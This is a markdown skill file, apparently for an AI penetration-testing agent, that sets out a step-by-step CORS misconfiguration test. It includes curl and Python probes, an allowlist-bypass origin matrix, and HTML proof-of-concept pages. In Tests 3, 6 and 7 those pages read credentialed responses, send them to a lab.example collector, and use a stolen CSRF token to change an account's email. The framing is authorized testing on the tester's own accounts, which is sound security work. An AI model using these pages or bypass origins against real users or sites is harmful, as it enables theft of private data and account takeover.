---
name: cors-misconfiguration
category: vulnerabilities
aliases: ["cors-misconfiguration"]
description: Executable CORS misconfiguration procedure - baseline and origin-reflection sweeps, null and subdomain-wildcard variants, the validator bypass matrix, preflight and simple-request divergence, a credentialed browser proof, decision tree, false positives, chain to impact, evidence bar and the platform handoff.
depends_on: [browser-session]
---

# CORS Misconfiguration

The browser's same-origin policy stops one origin from reading another origin's response. CORS is
the server's written permission for that read. The permission is granted by two response headers
(`Access-Control-Allow-Origin` and `Access-Control-Allow-Credentials`) and evaluated by the browser
byte for byte; a server that builds those headers from the request `Origin` has to reimplement a
security predicate in every middleware, proxy, route and environment.

The bug is a mismatch in that predicate: the server names an origin the attacker can reach, and
the browser lets the attacker's script read the authenticated body. The header pair is only half a
finding. The other half is a browser that actually reads the body with the victim's credential,
which needs the credential to be sent at all. That is decided by `SameSite` and by whether the
attacker's origin is same-site with the target, not by CORS. Read Test 1 before believing a
reflection.

A header that looks permissive and is never enforced is a false positive; a browser read of another
principal's body is a confirmed finding. This skill runs both halves with `curl`, `python3` and
`browser_session`, and ends at the platform handoff.

## Ground rules

- Use two identities you control. The victim is your test account A; the attacker page is your lab
  origin or test account B. Never target a real user's session to prove the read.
- Prove the read with your own account's data, then argue impact from what the same body would hold
  for a privileged victim. Do not change another principal's state.
- Redact tokens in written evidence to key name, length and at most four characters; the platform
  traffic store keeps the originals.
- One variable per request. The origin string is the variable; path, cookie, body and headers stay
  fixed inside a comparison.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Origin reflected verbatim | "The Origin header is data, not a decision" | `ACAO` equals the exact `Origin` you sent | Send a host you control; compare with a fixed legitimate origin |
| Allowlist tested as a string | "String matching is origin matching" | A crafted host is accepted (prefix, suffix, substring, no anchor) | Run the bypass matrix in Test 4 |
| Null origin accepted | "null is not an origin an attacker can produce" | `ACAO: null` with credentials | Sandboxed-iframe or `data:` page; Test 3 |
| Scheme not validated | "Host equality is origin equality" | `http://` origin accepted by an HTTPS API | Send an HTTP-scheme origin; Test 4 row 8 |
| Credentials flag always on | "`ACAC: true` is safe while the origin list is strict" | `ACAC: true` with any permissive origin | The pair in Test 2 is the finding, not either header alone |
| Wildcard replaced by reflection | "Reflecting fixes the `*` plus credentials browser rejection" | `ACAO` is your origin, not `*` | The common dev fix; Test 2 finds it |
| Per-route inconsistency | "CORS is configured once" | One route reflects, another allowlists | Inventory every route and host; Test 1 |
| Proxy or CDN adds CORS | "The app owns its headers" | `ACAO` appears from infrastructure the app did not configure | Compare origin/no-origin against two hops |
| Preflight only | "OPTIONS is where CORS is enforced" | `OPTIONS` answers permissively, the actual response is unchecked | Test 5 preflight/actual divergence |
| `Vary: Origin` missing | "The cache is keyed correctly" | Two origins, one cached `ACAO` | Cache boundary only; hand to `cache-poisoning` (Test 8) |
| Trusted subdomain wildcard | "Everything under the apex is ours" | `*.target.example` accepted | Needs a subdomain you can reach: takeover, XSS, user content |
| Internal origins trusted | "localhost is the operator's machine" | `http://localhost:3000` accepted by a prod API | Test 9; a victim browser can be pointed at script on localhost |
| Browser enforces WebSocket CORS | "The same policy covers sockets" | Handshake succeeds with an attacker `Origin` | No browser enforcement; `websocket-security` owns it |

## What this skill owns

| Question | Owner |
|---|---|
| The origin predicate, the `ACAO`/`ACAC` pair and a credentialed cross-origin read | this skill |
| Missing `event.origin` check or wildcard `targetOrigin` in a message listener | `postmessage-security` |
| Script-inclusion reads (JSONP, callback hijack) | `jsonp-cross-origin-leak` |
| Ambient-authority state change with no token (the CSRF half of a chain) | `csrf` |
| Cookie attributes, `SameSite` semantics, tossing, session lifetime | `session-security`, `cookie-tossing` |
| Inferring victim state without reading the body | `xs-leaks-client-side` |
| WebSocket handshake `Origin` validation | `websocket-security` |
| Caching of an origin-dependent response, `Vary` coverage and poisoning harm | `cache-poisoning` |
| Claiming a subdomain so the allowlist trusts you | `subdomain-takeover` |
| Driving the browser session and capturing its evidence | `browser-session` |

## Attack surface

| Response header | What it decides |
|---|---|
| `Access-Control-Allow-Origin` | Which origin may read the response; exact match, no path, no trailing slash |
| `Access-Control-Allow-Credentials` | Whether cookies and HTTP auth ride along; only `true` matters |
| `Access-Control-Allow-Methods` | Methods the preflight permits |
| `Access-Control-Allow-Headers` | Request headers the preflight permits |
| `Access-Control-Expose-Headers` | Response headers the script may read (data leak without a body) |
| `Access-Control-Max-Age` | How long the browser caches the preflight |

Implementation points, each its own predicate: server middleware (Express `cors`, `django-cors-headers`,
Rails `rack-cors`, Spring `@CrossOrigin`), reverse proxy (`nginx`, Apache, an nginx directive bound
to `$http_origin`), CDN or edge transform rules, API gateway per-resource settings, and per-route
overrides that silently win over the global default.

Request classes that decide whether a preflight happens:

- Simple: `GET`, `HEAD`, `POST` with `Content-Type` of `text/plain`, `application/x-www-form-urlencoded`
  or `multipart/form-data`, and no request header outside the safelist. No preflight.
- Preflighted: any other method, any other content type, any custom header. `OPTIONS` first.
- Credentialed: `credentials: 'include'` in the client; the server must answer both `ACAO` (exact,
  not `*`) and `ACAC: true`, and the cookie must be eligible to be sent (see Test 1).

## Discovery signals

| Signal | Where to look | What it indicates |
|---|---|---|
| `Access-Control-Allow-Origin` on any response | API and HTML responses, both authenticated and anonymous | CORS is configured; find the predicate |
| `Access-Control-Allow-Credentials: true` | Response headers | Credentialed reads are possible if the origin predicate is loose |
| `Vary: Origin` missing on an origin-dependent response | Response headers | Cache boundary: hand to `cache-poisoning` |
| `X-Cache`, `Age`, `CF-Cache-Status` on a CORS response | CDN or proxy front | Cached origin-dependent response; same handoff |
| WordPress `/wp-json/` exposed | Path probing, generator meta tag | Recurring CORS surface across WordPress deployments and plugin configs |
| JSON API accepting `application/x-www-form-urlencoded` | Content-type negotiation | Simple-request path; CSRF relevance even when the read is blocked |
| Session cookie missing `SameSite`, or `SameSite=None` | `Set-Cookie` on login | The precondition that makes a third-party browser read possible |
| `postMessage` handler with no origin check | `js_pipeline` over bundles, `traffic_blob` | Origin-trust sibling; `postmessage-security` owns the sink analysis |
| HTTP-scheme origin accepted in the allowlist | Send `http://app.target.example` | Network-position uplift: script injected into an HTTP origin reads the HTTPS API |
| A third-party iframe on the target | Rendered DOM, `browser_session` | A widget's own origin-trust bug can become real XSS on the parent |
| Many subdomains with different posture | Subdomain enumeration | The weakest subdomain's XSS or takeover satisfies a wildcard allowlist |
| User-specific JSON or HTML readable cross-origin | Authenticated endpoint probing | The exfiltration target once the predicate is broken |
| `Access-Control-Expose-Headers` on a token-bearing response | Response headers | Header-only data leak, no body needed |
| Duplicate `Access-Control-Allow-Origin` headers | Raw response inspection | Browser rejects the pair; diagnose before calling it exploitable |

## High-value targets

- API endpoints returning per-user records (profile, settings, billing, orders)
- Authentication and session endpoints (session info, token exchange, bootstrap JSON)
- Administrative JSON consumed by the operator console
- Export and download endpoints with user-scoped content
- Endpoints that emit a CSRF token or a password-reset token in the body
- `Access-Control-Expose-Headers` responses that expose a token header

## Required probes (completion gate)

A CORS row is complete only when every probe below has a verdict with evidence. Keep the matrix in
the run notes; a missing probe is a respawn, not a negative.

| Probe | What it proves |
|---|---|
| `baseline` | The route emits CORS headers at all, and what it emits without an `Origin` |
| `reflection` | The validator echoes an arbitrary origin verbatim |
| `credentials` | `ACAC: true` accompanies the permissive origin, and the cookie is eligible |
| `null` | `Origin: null` is accepted and a sandboxed context can reach it |
| `allowlist-bypass` | A browser-emittable variant of the allowlist is accepted |
| `preflight` | `OPTIONS` policy versus actual-request enforcement differ |
| `browser-read` | A real browser reads the body, not just the header pair |
| `principal-marker` | The body contains a value unique to another principal you control |
| `cache-boundary` | The response is cached without `Vary: Origin` (handoff only) |

## Decision tree

```
response to Origin: https://attacker.example on an authenticated route
|-- no Access-Control-Allow-Origin
|   |-- another route or host does emit it -> inventory problem, go back to Test 1
|   +-- ACAO only on OPTIONS -> no read; check the simple-request CSRF path instead (Test 5)
|-- ACAO: *
|   |-- ACAC: true -> browser rejects the pair; record the refusal, do not report a read
|   |   +-- non-cookie auth or a server-side consumer may still matter -> boundary note only
|   |-- ACAC absent -> public read; finding only if the body is another principal's data
|   +-- body has no data -> no impact
|-- ACAO: <your origin, exact>
|   |-- ACAC: true
|   |   |-- session cookie SameSite=None, or attacker origin same-site with the target
|   |   |   +-- browser reads a principal marker -> CONFIRMED (Tests 6, 7)
|   |   +-- session cookie Lax/Strict and attacker origin third-party
|   |       +-- header pair only; no credential is sent -> severity-capped header finding
|   |-- ACAC absent -> uncredentialed read; only non-cookie auth or public intel
|   +-- body has no per-user data -> impact gate fails
|-- ACAO: null (after Origin: null)
|   +-- ACAC: true and a sandboxed context reads a marker -> CONFIRMED null-origin (Test 3)
|-- ACAO: a fixed origin you do not control
|   +-- run the bypass matrix (Test 4); an emittable accepted variant is the finding
|-- different ACAO per Origin on a cacheable path
|   +-- no Vary: Origin -> cache-key finding; hand to cache-poisoning (Test 8)
+-- ACAO matches but differs by a slash, case or port
    +-- browser does not match -> not exploitable; fix the comparison in your notes
```

## Probe harness

Save this once; every python block below starts by loading it, so a test differs only in origins
or interpretation. Stdlib only, so it runs in the image.

```bash
cat > /tmp/cors_probe.py <<'PY'
import hashlib, os, time, urllib.error, urllib.request

BASE = os.environ.get("OBS_BASE", "https://target.example/api/me")
UA = "Mozilla/5.0 (compatible; obsidra-probe/1)"
WANT = ("access-control-allow-origin", "access-control-allow-credentials",
        "access-control-allow-methods", "access-control-allow-headers",
        "access-control-expose-headers", "access-control-max-age",
        "vary", "cache-control", "cf-cache-status", "x-cache", "age",
        "content-type", "content-length")

def get(url=None, origin=None, method="GET", headers=None, body=None, timeout=20.0):
    """One request. origin=None means no Origin header (server-to-server baseline)."""
    h = {"User-Agent": UA, "Accept": "*/*"}
    if origin is not None:
        h["Origin"] = origin
    h.update(headers or {})
    req = urllib.request.Request(url or BASE, data=body, method=method, headers=h)
    t0 = time.monotonic()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw, code, hdrs = r.read(), r.status, r.headers
    except urllib.error.HTTPError as e:
        raw, code, hdrs = e.read(), e.code, e.headers
    except Exception as e:
        return {"status": 0, "len": 0, "sha": "", "acao": None, "acac": None,
                "ms": int((time.monotonic() - t0) * 1000), "err": repr(e),
                "headers": {}, "raw": b""}
    low = {k.lower(): v for k, v in hdrs.items()}
    return {"status": code, "len": len(raw),
            "sha": hashlib.sha256(raw).hexdigest()[:16],
            "acao": low.get("access-control-allow-origin"),
            "acac": low.get("access-control-allow-credentials"),
            "ms": int((time.monotonic() - t0) * 1000), "err": "",
            "headers": {k: low.get(k) for k in WANT if low.get(k) is not None},
            "raw": raw}

def fmt(d):
    return "status=%s len=%s acao=%r acac=%r err=%s" % (
        d["status"], d["len"], d["acao"], d["acac"], d["err"] or "-")

def sweep(origins, **kw):
    """Print one line per origin and return the dict of results."""
    out = {}
    for o in origins:
        d = get(origin=o, **kw)
        out[o] = d
        print("%-52s %s" % (str(o), fmt(d)))
    return out
PY
```

Every result row is quoted as `status`, `len`, `ACAO`, `ACAC`; a reflected value is compared to the
exact origin string you sent, never to a substring.

## Test 1: Baseline, capture and the credential precondition

Reuse captured traffic before sending anything again, and record the credential story before
testing origins: a reflection that arrives without a cookie is not a credentialed read.

```bash
# platform: reuse captured traffic first
# traffic_search(host="target.example", contains="/api/me")
# traffic_get(id="<row id>")

T=https://target.example
for i in 1 2 3; do
  curl -sS -o /tmp/cors_base.$i -D /tmp/cors_base.$i.h \
    -w "status=%{http_code} len=%{size_download}\n" "$T/api/me"
done
sha256sum /tmp/cors_base.1 /tmp/cors_base.2 /tmp/cors_base.3
grep -icE '^access-control-allow-origin:' /tmp/cors_base.1.h
grep -iE '^(access-control-allow-origin|access-control-allow-credentials|vary|cache-control|age|cf-cache-status|x-cache):' /tmp/cors_base.1.h
```

Login with a test account and read the cookie attributes. `obsidra_test_account` supplies the
account; `reveal` returns the credential.

```bash
T=https://target.example
JAR=/tmp/cors_victim.jar
# platform: obsidra_test_account(action="plan", host="target.example")
# platform: obsidra_test_account(action="register", host="target.example", max_accounts=2)
# platform: obsidra_test_account(action="reveal", id="<id>", reveal=true)
curl -sS -c "$JAR" -o /tmp/cors_login.body -D /tmp/cors_login.hdr \
  -w "login status=%{http_code}\n" -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"victim@example.test","password":"REPLACE_WITH_TEST_ACCOUNT"}'
grep -iE '^set-cookie:' /tmp/cors_login.hdr | tr ';' '\n' | grep -iE 'samesite|domain|secure|httponly|path'
```

Read the verdict before testing any origin:

| `Set-Cookie` observation | Consequence for the browser proof |
|---|---|
| `SameSite=None; Secure` | A third-party attacker page can send the cookie; the classic proof works |
| `SameSite=Lax` or `Strict` | A third-party subresource fetch sends no cookie; prove the read with a same-site attacker origin (a subdomain you control or a user-content host under the apex) |
| `Domain=.target.example` | Sibling subdomains are same-site; a wildcard allowlist plus any subdomain you can reach is the path |
| `HttpOnly` | The browser read still works; only a script-level cookie theft would be blocked |
| Two cookies with the same name on different paths | The server may pick either; record which one the API accepted |

```python
exec(open("/tmp/cors_probe.py").read())
rows = [get(None) for _ in range(3)]
print([fmt(d) for d in rows])
print("vary/no-origin:", rows[0]["headers"])
```

## Test 2: Reflection and the credentialed pair

The confirmed shape is `ACAO` equal to an origin you control, `ACAC: true`, and a cookie that can
be sent. Send the baseline, a legitimate origin and an attacker origin against the same path.

```bash
T=https://target.example/api/me
for O in "https://app.target.example" "https://attacker.example"; do
  printf '%-40s ' "$O"
  curl -sS -o /dev/null -D /tmp/cors_h -H "Origin: $O" "$T"
  acao=$(grep -i '^access-control-allow-origin:' /tmp/cors_h | tr -d '\r' | cut -d' ' -f2-)
  acac=$(grep -i '^access-control-allow-credentials:' /tmp/cors_h | tr -d '\r' | cut -d' ' -f2)
  dup=$(grep -ciE '^access-control-allow-origin:' /tmp/cors_h)
  printf 'ACAO=%s ACAC=%s count=%s\n' "${acao:-none}" "${acac:-none}" "$dup"
done
```

```python
exec(open("/tmp/cors_probe.py").read())
rows = sweep([None, "https://app.target.example", "https://attacker.example"])
att = rows["https://attacker.example"]
print("reflected:", att["acao"] == "https://attacker.example")
print("credentials:", att["acac"])
print("expose-headers:", att["headers"].get("access-control-expose-headers"))
print("first 200 bytes of the reflected body:", att["raw"][:200])
```

Verdict rules:

- `ACAO` exactly equals the sent origin and `ACAC` is `true` -> the credentialed pair exists; go to
  the browser proof (Test 6) and the data gate.
- `ACAO` has a trailing slash, a different case, or a path -> the browser does not match it; note
  the comparison and move on.
- More than one `ACAO` header -> browsers fail the check; a duplicate-header bug is worth a note,
  not a read.
- `ACAO: *` with `ACAC: true` -> mark as browser-refused (Test 6 records the refusal).
- `ACAO: *` with `ACAC` absent -> uncredentialed read. It is exploitable when the credential is not
  ambient: a bearer token the attacker's script already holds (leaked through a URL, another origin
  or a log) is attached by that script, so the wildcard only has to allow the read, and no cookie is
  involved. Also exploitable when the body holds sensitive data readable without authentication, or
  a security-sensitive value that is not bound to the reader's credential (a public API key, a
  signed link), so knowing it is useful to an attacker.
- `ACAC` absent -> uncredentialed read only; do not claim an authenticated impact.

## Test 3: Null origin

`null` is the serialized origin of an opaque context: a sandboxed iframe or frame with
`srcdoc`/`data:` content, a `file://` page, some redirect chains and some browser-initiated
requests. A server that answers
`ACAO: null` with credentials accepts an origin the attacker can create without registering a
domain.

```bash
curl -sS -o /dev/null -D /tmp/cors_null.h \
  -H 'Origin: null' https://target.example/api/me
grep -iE '^(access-control-allow-origin|access-control-allow-credentials|vary):' /tmp/cors_null.h
```

```python
exec(open("/tmp/cors_probe.py").read())
d = get(origin="null")
print(fmt(d))
print("accepted:", d["acao"] == "null")
```

Sandboxed proof, served from a lab origin you control. The inner document is opaque, so its fetch
sends `Origin: null`; the parent receives the body and forwards it to your collector.

```html
<!-- cors-null-poc.html: run in the VICTIM browser profile with your own account -->
<script>
const COLLECT = "https://lab.example/collect";
const inner = `
  fetch("https://target.example/api/me", {credentials: "include"})
    .then(r => r.text())
    .then(t => parent.postMessage({ok: true, body: t}, "*"))
    .catch(e => parent.postMessage({ok: false, err: String(e)}, "*"));
`;
window.addEventListener("message", (e) => {
  fetch(COLLECT, {method: "POST", mode: "no-cors", body: JSON.stringify(e.data)});
});
const f = document.createElement("iframe");
f.setAttribute("sandbox", "allow-scripts");
f.srcdoc = "<script>" + inner + "<" + "/script>";
document.body.appendChild(f);
</script>
```

Platform path: serve the file from a local listener (`python3 -m http.server 8099 --directory
/tmp/corslab`), `oob_create` a channel and put its URL in `COLLECT`, then `browser_session` with
`action="open"` and `action="navigate"` to the lab URL in the profile where victim account A is
logged in. Read the hit with `oob_hits`, then confirm the target fetch with `traffic_search`.

The null-origin read has the same credential precondition as Test 2: an opaque origin is cross-site,
so a `SameSite=Lax` cookie is not sent. A null-origin acceptance with no cookie is still a
validator defect; record it with that limitation and look for a same-site route.

## Test 4: Allowlist bypass matrix

Every allowlist implementation encodes an assumption about what an origin string looks like. Test
each row against the same path, then keep only the rows a victim browser can emit for the proof.

| Validator defect | Origin to send | Browser-emittable | Why it works and where it is reachable |
|---|---|---|---|
| `endsWith("target.example")` on a full URL | `https://attacker.example/target.example` | no | Only where the same validator reads `Referer` or a redirect parameter; an `Origin` has no path |
| `endsWith("target.example")` on the origin string | `https://eviltarget.example` | yes | A domain whose string ends with the allowlist suffix; you register it |
| `startsWith("https://target.example")` | `https://target.example.attacker.example` | yes | The attacker host begins with the allowed origin string |
| `includes("target.example")` | `https://attacker-target.example` | yes | Substring match on a host you own |
| `/target\.example$/` with no scheme or host anchor | `https://eviltarget.example` | yes | Regex matches the end of the string without a host boundary; the bare apex may itself fail the check, which is a bug in the validator, not a bypass |
| `/^https?:\/\/.*target\.example$/` | `https://evil.target.example` | yes | `.*` consumes an attacker-chosen prefix |
| `Origin: null` accepted | sandboxed iframe, `data:` URL, `file://` page | yes | Opaque contexts serialize as `null` |
| Scheme not compared | `http://app.target.example` | conditional | Needs a network position to inject script into an HTTP page, and no HSTS for that host. The HTTP page is cross-site with the HTTPS API under schemeful `SameSite`, so the session cookie must be `SameSite=None` for the credential to ride along |
| Port not compared | `https://target.example:8443` | no | Browsers omit the default port; reachable only where the allowed host exposes another service, or the validator reads non-`Origin` input |
| Case-sensitive compare | `https://TARGET.EXAMPLE` | no | Browsers serialize hosts lowercase, so this fails closed; it fingerprints the comparison |
| Unicode or normalization gap | a punycode label you registered | yes, with a real domain | Only where the validator decodes or folds the host; a browser never emits a percent-encoded host |
| Trailing dot in the host | `https://eviltarget.example.` | legacy/edge | Defeats a validator that strips the dot and then runs a suffix check |
| Backtick in the host | `https://target.example` + backtick + `attacker.example` | Safari legacy | Historic Safari hostname parsing; keep as a low-probability check |
| Underscore in a label | `https://target_example.attacker.example` | yes | A word-boundary regex over `target` matches the label prefix |
| `*` replaced by reflection | any origin you control | yes | The usual dev fix for the `*` plus credentials browser rejection |

```python
exec(open("/tmp/cors_probe.py").read())
variants = {
    "attacker":            "https://attacker.example",
    "suffix":              "https://eviltarget.example",
    "prefix":              "https://target.example.attacker.example",
    "substring":           "https://attacker-target.example",
    "unanchored-regex":    "https://evil.target.example",
    "trailing-dot":        "https://eviltarget.example.",
    "underscore":          "https://target_example.attacker.example",
    "null":                "null",
    "port":                "https://target.example:8443",
    "case":                "https://TARGET.EXAMPLE",
    "path-suffix":         "https://attacker.example/target.example",
    "http-scheme":         "http://app.target.example",
}
for label, origin in variants.items():
    d = get(origin=origin)
    accepted = d["acao"] == origin
    print("%-18s accepted=%-5s acac=%-5s status=%s" % (
        label, accepted, d["acac"], d["status"]))
```

A row is only a finding when the accepted origin is one a victim browser can emit, the credentials
flag is on, and the cookie is eligible. Rows that only a non-browser client can send are evidence of
the validator's logic; record them, then look for the emittable sibling (the suffix row and the
prefix row are the common pair).

## Test 5: Preflight, simple requests and preflight caching

Two independent checks: what `OPTIONS` promises, and what the actual response enforces. A server
that validates `Origin` only on `OPTIONS` lets the actual request through; the browser then decides
whether the script may read the answer.

```bash
T=https://target.example
curl -sS -o /dev/null -D /tmp/cors_pf.h -X OPTIONS "$T/api/profile" \
  -H 'Origin: https://attacker.example' \
  -H 'Access-Control-Request-Method: DELETE' \
  -H 'Access-Control-Request-Headers: content-type, x-method-override'
grep -iE '^(access-control-allow-origin|access-control-allow-credentials|access-control-allow-methods|access-control-allow-headers|access-control-max-age|vary):' /tmp/cors_pf.h

# the actual request: same origin, no preflight gate, simple content type
curl -sS -o /tmp/cors_post.body -D /tmp/cors_post.h -X POST "$T/api/profile" \
  -H 'Origin: https://attacker.example' -H 'Content-Type: text/plain' \
  --data-binary '{"displayName":"cors-probe"}'
grep -iE '^(access-control-allow-origin|access-control-allow-credentials|vary):' /tmp/cors_post.h
```

```python
exec(open("/tmp/cors_probe.py").read())
# preflight: does the middleware name the attacker origin and the method it was asked about?
pre = get(origin="https://attacker.example", method="OPTIONS", headers={
    "Access-Control-Request-Method": "DELETE",
    "Access-Control-Request-Headers": "content-type, x-method-override"})
print("preflight", fmt(pre))
print("allows:", pre["headers"].get("access-control-allow-methods"),
      pre["headers"].get("access-control-allow-headers"),
      "max-age:", pre["headers"].get("access-control-max-age"))
# actual request: is the origin checked again?
actual = get(origin="https://attacker.example", method="POST",
             headers={"Content-Type": "text/plain"},
             body=b'{"displayName":"cors-probe"}')
print("actual   ", fmt(actual))
```

Interpretation:

- Preflight permissive and actual request also permissive -> the whole cross-origin write is open.
- Preflight permissive, actual request has no `ACAO` -> the write may execute but the script cannot
  read the result; report as a CSRF-amplified state change, not a read.
- Preflight absent (`404`/`405` on `OPTIONS`) but the simple request goes through -> the endpoint
  was never CORS-enabled for complex requests; test the simple-request surface only.
- `Max-Age` present -> the preflight is cached; a permissive preflight outlives a later server fix
  for up to that window.

Preflight cache abuse, all four still worth a probe:

1. Long `Max-Age` turns one permissive preflight into a durable browser-side grant; the browser skips
   `OPTIONS` for the whole window even after the server tightens.
2. A blanket preflight that allows methods the endpoint rejects makes the browser send `DELETE` or
   `PUT` directly; if the endpoint only enforced CORS on `OPTIONS`, the state change lands.
3. A CDN-cached `OPTIONS` response without an origin-keyed cache serves one origin's permissive
   preflight to every origin; confirm with a unique cache buster and hand the cache finding to
   `cache-poisoning`.
4. With `Max-Age: 0`, browsers may still batch preflight checks inside one page lifecycle; a rapid
   follow-up request can skip a fresh preflight.

Method override is not a preflight-free browser technique: `X-HTTP-Method-Override` is a custom
header, so the browser preflights it. It becomes exploitable in three ways, each tested separately:
the preflight allows the override header for your origin and the actual request does not re-check
the origin; a body field such as `_method=DELETE` is honored on a simple form-encoded POST; or a
proxy or non-browser client injects the header server-side.

```bash
T=https://target.example
# body-field override: simple request, no custom header, so no preflight
curl -sS -o /dev/null -D /tmp/cors_mo.h -X POST "$T/api/profile" \
  -H 'Origin: https://attacker.example' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'displayName=cors-probe&_method=DELETE'
grep -iE '^(access-control-allow-origin|access-control-allow-credentials):' /tmp/cors_mo.h
```

## Test 6: Browser proof and exfiltration

The header pair is not a finding until a browser with the victim's credential reads the body. Serve
one page from a lab origin, have it fetch the target with credentials, and forward what came back
to a collector you can read.

```html
<!-- cors-read-poc.html: runs in the VICTIM browser profile with your own account -->
<script>
const TARGET  = "https://target.example/api/me";
const COLLECT = "https://lab.example/collect";
fetch(TARGET, {credentials: "include"})
  .then(r => r.text())
  .then(t => fetch(COLLECT, {method: "POST", mode: "no-cors",
                             body: JSON.stringify({url: TARGET, body: t})}))
  .catch(e => fetch(COLLECT, {method: "POST", mode: "no-cors",
                              body: JSON.stringify({url: TARGET, err: String(e)})}));
</script>
```

Steps:

1. `oob_create` a channel; put its URL in `COLLECT`. Serve the file from a local listener or the lab
   origin you control.
2. Log victim account A into the target in a `browser_session` profile.
3. `browser_session` `action="navigate"` to the lab page in that same profile.
4. `oob_hits` with the token; a hit carrying the body is the browser read.
5. `traffic_search` for the target request from the browser and `traffic_get` for the pair; bind
   both the attacker page and the target exchange to the finding later.
6. `browser_session` `action="screenshot"` for the rendered proof.

Controls that make the proof honest:

- The same page in a clean profile with no target session must return a login page, a `401`, or the
  anonymous body. If it returns the same data, the endpoint is not authenticated and the finding is
  something else.
- Record whether the cookie was sent: the captured request's `Cookie` header (via `traffic_get`) is
  the difference between a credentialed read and an anonymous one.
- Compare the marker with account B's marker from the same endpoint: a field that changes between
  the two accounts is a principal marker.

Exfil channels, when the page's own CSP or `connect-src` blocks `fetch`: a `new Image().src` GET
beacon (base64 or URL-encoded body, URL length limits apply) and a hidden form navigation both
carry the body to the collector. The beacon technique from the original field write-ups still works;
the collector hit is what matters, not the channel.

A quick non-browser check of what the browser should do, useful before spending a browser round:

```bash
T=https://target.example
curl -sS -b /tmp/cors_victim.jar -D /tmp/cors_cred.h \
  -H 'Origin: https://attacker.example' -o /tmp/cors_cred.body "$T/api/me"
grep -iE '^(access-control-allow-origin|access-control-allow-credentials):' /tmp/cors_cred.h
grep -oE '[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+' /tmp/cors_cred.body | head -3
```

## Test 7: From read to state change

The severity difference between a data leak and an account takeover is whether the read yields a
value that lets the attacker act. The classic pair: read the victim's CSRF token over CORS, then
submit a state-changing request that carries it.

1. Find a GET that renders a token: settings page HTML with a `<meta>` token, a bootstrap JSON with
   `csrfToken`, or a `/api/session` body.
2. Prove the read from the attacker page (Test 6) with account A as victim.
3. Build the state change as a form POST from the attacker page using the stolen token; a top-level
   form navigation also carries `SameSite=Lax` cookies, which a cross-site `fetch` does not.
4. Verify the change with a fresh authenticated request, then revert it. Use your own account.
5. Keep both requests in the evidence: the token read and the state change that used it.

```html
<!-- cors-token-chain.html: victim profile, own account -->
<script>
const COLLECT = "https://lab.example/collect";
fetch("https://target.example/api/session", {credentials: "include"})
  .then(r => r.json())
  .then(s => {
    const form = document.createElement("form");
    form.method = "POST";
    form.action = "https://target.example/api/email";
    for (const [k, v] of Object.entries({email: "attacker@example.test",
                                         csrf: s.csrfToken})) {
      const i = document.createElement("input");
      i.name = k; i.value = v; form.appendChild(i);
    }
    document.body.appendChild(form);
    fetch(COLLECT, {method: "POST", mode: "no-cors",
                    body: JSON.stringify({csrf: s.csrfToken})});
    form.submit();
  });
</script>
```

If the endpoint requires a custom header for the state change, the browser preflights it; use Test 5
to learn whether the preflight admits your origin. If the state change needs `SameSite=None` and
the cookie is `Lax`, the top-level form is the only browser path and the read half is not available
from a third-party origin; record the capped severity.

## Test 8: Cache-key boundary

An origin-dependent response served from a shared cache is a cache-key problem, not a CORS problem.
Test it only to decide the handoff: does the cache key include `Origin`?

```bash
T=https://target.example/api/config
for O in "https://attacker.example" "https://legit.example"; do
  printf '%-32s ' "$O"
  curl -sS -o /dev/null -D /tmp/cors_cache.h -H "Origin: $O" "$T"
  acao=$(grep -i '^access-control-allow-origin:' /tmp/cors_cache.h | tr -d '\r' | cut -d' ' -f2-)
  vary=$(grep -i '^vary:' /tmp/cors_cache.h | tr -d '\r')
  age=$(grep -i '^age:' /tmp/cors_cache.h | tr -d '\r')
  cache=$(grep -iE '^(cf-cache-status|x-cache|x-proxy-cache):' /tmp/cors_cache.h | tr -d '\r')
  printf 'ACAO=%s %s %s %s\n' "${acao:-none}" "${vary:-vary:absent}" "$age" "$cache"
done
```

If the second origin receives the first origin's `ACAO`, the browser will reject that value for its
own origin: the impact is cache pollution and denial for cross-origin consumers, not a read. Hand it
to `cache-poisoning` with the two raw responses; do not file it as CORS. `Vary: Origin` on the
response and a cache status of `DYNAMIC`/`BYPASS` both close the boundary.

## Test 9: Adjacent surfaces

- Internal origins: send `Origin: http://localhost:3000`, `http://127.0.0.1:8080` and
  `http://localhost`. Internal applications often allowlist localhost while production does not; a
  victim browser can be made to run script on a local origin through another finding (local dev
  server, a malicious extension page, or a DNS-rebinding setup), which then reads internal data with
  the victim's network position.
- HTTP-scheme origins: send `Origin: http://app.target.example` to the HTTPS API. If accepted, the
  uplift is a same-network attacker injecting script into the HTTP page; HSTS on the apex or a
  preload entry closes it for the hosts covered, and HSTS does not cover a host the victim has never
  visited over HTTPS. The HTTP page is cross-site with the HTTPS API under schemeful `SameSite`, so
  the session cookie must be `SameSite=None` for the read to be credentialed.
- WebSocket: the browser sends `Origin` on the handshake and does not apply CORS. Test the handshake
  and hand the finding to `websocket-security`.

```bash
T=https://target.example
# the handshake rides over HTTP/1.1; curl upgrades, it does not speak the frames
curl -sS -i -N --http1.1 --max-time 5 \
  -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H 'Origin: https://attacker.example' "$T/socket" | head -n 12
```

- postMessage: `js_pipeline` the bundles for `addEventListener("message"` and hand the handler to
  `postmessage-security`. Origin-check failure there is an origin-trust bug, not CORS.
- JSONP: an endpoint that wraps JSON in a caller-supplied callback is a script-inclusion read;
  `jsonp-cross-origin-leak` owns it.
- Browser-specific origin serialization: older engines have emitted different `Origin` formats and
  Safari historically accepted a backtick in a hostname. Test with the browser you can drive and
  record its version; do not assume one engine's serialization for every victim.
- Legacy cross-origin policy files: `crossdomain.xml` and `clientaccesspolicy.xml` still exist on
  some estates and grant Flash and Silverlight style access; a wildcard entry there is a sibling
  finding with its own owner, not a CORS read.

## Framework and CDN defaults

| Technology | Default CORS behavior | Misconfiguration risk |
|---|---|---|
| Express `cors()` with no options | `ACAO: *` | Safe for public APIs; dangerous once `credentials: true` is added without an allowlist |
| Express `cors({origin: true})` | Reflects the request origin verbatim | Full reflected-origin bypass; seen in production |
